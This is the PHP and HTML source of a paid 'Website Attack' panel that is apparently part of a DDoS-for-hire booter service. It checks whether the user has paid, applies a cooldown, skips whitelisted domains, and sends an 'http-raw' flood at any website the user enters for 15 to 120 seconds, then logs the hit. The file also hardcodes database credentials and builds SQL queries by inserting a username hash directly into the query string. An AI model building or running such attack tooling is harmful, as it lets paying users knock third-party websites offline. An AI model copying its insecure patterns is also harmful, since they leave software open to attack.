<?php
include '../../../includes/misc/autoload.phtml';
include '../../../includes/api/1.0/autoload.phtml';
include '../../../includes/api/shared/autoload.phtml';
include '../../../includes/dashboard/autoload.phtml';
include '../../includes/variables.php';
$servername = "localhost";
$username = "keyauth";
$password = "mynewpassword";
$database = "restorecord";

ini_set('display_errors', 1);
ini_set('display_startup_errors', 1);
error_reporting(E_ALL);


$conn = new mysqli($servername, $username, $password, $database);

if ($conn->connect_error) {
    die(json_encode(['error' => 'Connection failed: ' . $conn->connect_error]));
}

ob_start();

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

function CustomStringDecrypt($decryptionKey) {
    global $conn;
    
    $stmt = $conn->prepare("SELECT * FROM customencryptiondb WHERE stringkey = ?");
    if (!$stmt) {
        die('Prepare failed: ' . $conn->error);
    }
    if ($stmt) {
        $stmt->bind_param("s", $decryptionKey);
        $stmt->execute();
        $result = $stmt->get_result();

        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            return $row['stringraw'];
        }
    }

    return false;
}

$AlreadyPurchased = false;
$IsAdmin = false;
$expiry = 1;
if (isset($_SESSION['udpullerusername'])) {
    $username = $_SESSION['udpullerusername'];
    $sha_username = sha1($username);
    
    $query = $conn->query("SELECT * FROM udpulleraccounts WHERE username = '$sha_username'");
    
    if ($query->num_rows <= 0) {
        header("Location: ../../login/");
        exit();
    }
    
    $userData = $query->fetch_assoc();
    
    if ($userData['purchased'] == 1) {
        $AlreadyPurchased = true;
        $expiry = $userData['expiry'];
        $admin = $userData['admin'];
    } else {
        $AlreadyPurchased = false;
    }
} else {
    header("Location: ../../login/");
    exit();
}

function check_purchased() {
    global $AlreadyPurchased, $expiry, $conn;
    if ($AlreadyPurchased == true) {
        if (time() > $expiry) {
            $username = $_SESSION['udpullerusername'];
            $sha_username = sha1($username);
            
            $query = $conn->query("UPDATE udpulleraccounts SET purchased = 0, expiry = 0 WHERE username = '$sha_username'");            
            header("Location: " . $_SERVER['PHP_SELF']);
            exit();
        }
    }
}

check_purchased();

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}
function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

function EncryptIPHASHING($string, $enckey) {
    $iv = '1234567890123456';
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, $iv));
}

function DecryptIPHASHING($string, $enckey) {
    $iv = '1234567890123456'; 
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, $iv);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['host']) && isset($_POST['time'])) {
    header('Content-Type: application/json');
    $host = $_POST['host'];
    $time = $_POST['time'];

    $parsed_url = parse_url($host);
    if (!$parsed_url || !isset($parsed_url['host'])) {
        echo json_encode([
            'error' => $data['error'] ?? false,
            'success' => empty($data['error']),
            'host' => $data['target'] ?? null,
            'message' => "Invalid URL Format, Missing https:// ?",
        ]);
        exit();
    }
    $domain = $parsed_url['host'];
    $whitelist_stmt = $conn->prepare("SELECT id FROM websitewhitelist WHERE website = ?");
    
    if (!$whitelist_stmt) {
        echo json_encode(['error' => 'Prepare failed: ' . $conn->error]);
        exit();
    }

    $whitelist_stmt->bind_param('s', $domain);

    if ($whitelist_stmt->execute()) {
        $whitelist_result = $whitelist_stmt->get_result();
        
        if ($whitelist_result->num_rows > 0) {
            echo json_encode([
                'error' => $data['error'] ?? false,
                'success' => empty($data['error']),
                'host' => $data['target'] ?? null,
                'message' => "Website Is Whitelisted",
            ]);
            $whitelist_stmt->close();
            exit();
        }
    } else {
        echo json_encode(['error' => 'Whitelist check failed: ' . $whitelist_stmt->error]);
        exit();
    }

    $whitelist_stmt->close();

    if (isset($sha_username)) {
        $stmt = $conn->prepare("SELECT lastddostime FROM udpulleraccounts WHERE username = ?");
        if (!$stmt) {
            echo json_encode(['error' => 'Prepare failed: ' . $conn->error]);
            exit();
        }

        $stmt->bind_param('s', $sha_username);
        $stmt->execute();
        $stmt->bind_result($lastddostime);
        $stmt->fetch();
        $stmt->close();

        if (!$admin == false) {
            if ($lastddostime && (time() - $lastddostime) <= 120) {
                echo json_encode(['error' => true, 'success' => false, 'message' => 'Cooldown Is 120 Seconds, You Must Wait.']);
                exit();
            }
        }
    } else {
        echo json_encode(['error' => true, 'success' => false, 'message' => "Username Not Provided"]);
        exit();
    }

    $lastddostime = time();

    if (isset($sha_username)) {
        
        $update_stmt = $conn->prepare("UPDATE udpulleraccounts SET lastddostime = ? WHERE username = ?");
        if (!$update_stmt) {
            echo json_encode(['error' => 'Prepare failed: ' . $conn->error]);
            exit();
        }

        $update_stmt->bind_param('is', $lastddostime, $sha_username);
        
        if ($update_stmt->execute()) {
            $update_stmt->close();
        } else {
            echo json_encode(['error' => 'Failed to update lastddostime: ' . $update_stmt->error]);
            exit();
        }
    } else {
        echo json_encode(['error' => true, 'success' => false, 'message' => "Username Not Provided"]);
        exit();
    }

    $response = SendAttackRequest($host, "http-raw", $time, 443);

    $data = json_decode($response, true);

    $message = "Sent Attack For " . $time . " Seconds";
    if (!empty($data['error'])) {
        $message = "Error While Sending Attack...";
    } else {
        SendHitLog($username, $data['target']);
        if (!empty($data['target'])) {
            if (isset($sha_username)) {
        
                $update_stmt = $conn->prepare("UPDATE udpulleraccounts SET lastddostime = ? WHERE username = ?");
                if (!$update_stmt) {
                    echo json_encode(['error' => 'Prepare failed: ' . $conn->error]);
                    exit();
                }
        
                $update_stmt->bind_param('is', $lastddostime, $sha_username);
                
                if ($update_stmt->execute()) {
                    $update_stmt->close();
                } else {
                    echo json_encode(['error' => 'Failed to update lastddostime: ' . $update_stmt->error]);
                    exit();
                }
            } else {
                echo json_encode(['error' => true, 'success' => false, 'message' => "Username Not Provided"]);
                exit();
            }
            $message .= " (" . ($data['target'] ?? 'Unknown') . ")";
        }
    }

    echo json_encode([
        'error' => $data['error'] ?? false,
        'success' => empty($data['error']),
        'host' => $data['target'] ?? null,
        'message' => $message,
    ]);
    exit();
}



include "../../includes/sidebar.php";

?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Website Attack</title>
    <link href="https://fonts.googleapis.com/css2?family=Source+Code+Pro:wght@400&display=swap" rel="stylesheet">
    <style>
        body {
            font-family: 'Source Code Pro', monospace;
            background-color: #0d1238;
            color: #ffffff;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            flex-direction: column;
        }
        h1 {
            font-size: 24px;
            margin-bottom: 20px;
        }
        .wrapper-container {
            background-color: #2a2f50; /* Lighter background color */
            padding: 20px;
            border-radius: 15px; /* Outer rounded corners */
            box-shadow: 0 0 15px rgba(0, 0, 0, 0.3); /* Soft shadow for effect */
        }
        .form-container {
            background-color: #1c223a;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.5);
        }
        .input-group {
            display: flex;
            align-items: center;
        }
        #host {
            padding: 10px;
            width: 250px;
            background-color: #2c2f3a;
            border: 1px solid #444;
            border-radius: 5px;
            color: #fff;
            margin-right: 10px;
            font-family: 'Source Code Pro', monospace;
        }
        #host:focus {
            border-color: #2196F3;
            outline: none;
        }
        #submitButton {
            padding: 10px 20px;
            background-color: #2196F3;
            border: none;
            border-radius: 5px;
            color: #fff;
            cursor: pointer;
            transition: background-color 0.3s;
        }
        #submitButton:hover {
            background-color: #1976D2;
        }
        #output {
            margin-top: 20px;
            background-color: #222;
            padding: 10px;
            border-radius: 5px;
            color: #bbb;
            width: 100%;
            text-align: left;
        }
        .output-box {
            background-color: #222;
            padding: 15px;
            margin-top: 15px;
            border-radius: 10px;
            width: 100%;
        }
        .output-box pre {
            margin: 0;
            color: #f1f1f1;
        }
        .toggle-container {
            display: flex;
            align-items: center;
            font-family: 'Arial', sans-serif;
            color: #fff;
        }

        .toggle-label {
            margin-right: 10px;
            font-size: 16px;
        }

        .toggle-switch {
            position: relative;
            width: 50px;
            height: 25px;
        }

        .toggle-switch input {
            opacity: 0;
            width: 0;
            height: 0;
        }
        .slider-container {
            margin-top: 15px;
            width: 100%;
            display: flex;
            flex-direction: column;
            align-items: flex-start;
        }
        .slider {
            width: 500px; /* Increased width */
            height: 5px;
            background-color: #444;
            border-radius: 5px;
            margin-top: 5px;
        }
        .slider input {
            width: 100%;
            background-color: transparent;
            border: none;
            outline: none;
        }
        .slider-output {
            color: #bbb;
            margin-top: 5px;
            font-size: 14px;
        }
        .action-buttons {
            display: flex;
            justify-content: space-between;
            margin-top: 20px;
        }
        .red-button {
            background-color: #f44336;
            padding: 10px 20px;
            border: none;
            color: white;
            cursor: pointer;
            border-radius: 5px;
        }
        .grey-button {
            background-color: #222;
            padding: 10px 20px;
            border: 1px solid #555;
            color: white;
            cursor: pointer;
            border-radius: 5px;
        }
    </style>
</head>
<body>

<div class="wrapper-container">
    <div class="form-container">
        <h1>Website Attack</h1>
        <div class="input-group">
            <?php if ($AlreadyPurchased) { ?>
                <input type="text" id="host" placeholder="Enter Website">
                <button id="submitButton" onclick="DDOS()">DDOS</button>
            <?php } else { ?>
                <div style="color: red; margin-top: 10px;">Purchase First!</div>
            <?php } ?>
        </div>
        <div class="input-group">
        <?php if ($AlreadyPurchased) { ?>
            <div class="slider-container">
                <input type="range" id="timeSlider" min="15" max="120" value="60">
                <div class="slider-output" id="sliderValue">60 Seconds</div>
            </div>
            <?php } ?>
        </div>
        <?php if ($AlreadyPurchased) { ?>
            <div id="output" class="output-box">
                Output:
            </div>
        <?php } ?>
    </div>
</div>


    <script>
        const timeSlider = document.getElementById('timeSlider');
        const sliderValue = document.getElementById('sliderValue');

        timeSlider.addEventListener('input', function() {
            sliderValue.textContent = timeSlider.value + " Seconds";
        });

        function DDOS() {
            const host = document.getElementById('host').value;
            const time = document.getElementById('timeSlider').value;
            if (host) {
                const xhr = new XMLHttpRequest();
                xhr.open("POST", "index.php", true);
                xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
                xhr.onload = function() {
                    //console.log(xhr.responseText);  
                    try {
                        const response = JSON.parse(xhr.responseText);
                        document.getElementById('output').innerHTML = `
                            <pre>${response.message}</pre>
                        `;
                    } catch (e) {
                        console.error(e);
                        document.getElementById('output').textContent = 'Try Again.';
                    }
                };

                xhr.send(`host=${encodeURIComponent(host)}&time=${encodeURIComponent(time)}`);
            } else {
                document.getElementById('output').textContent = 'Please Enter A IP.';
            }
        }
    </script>

</body>
</html>
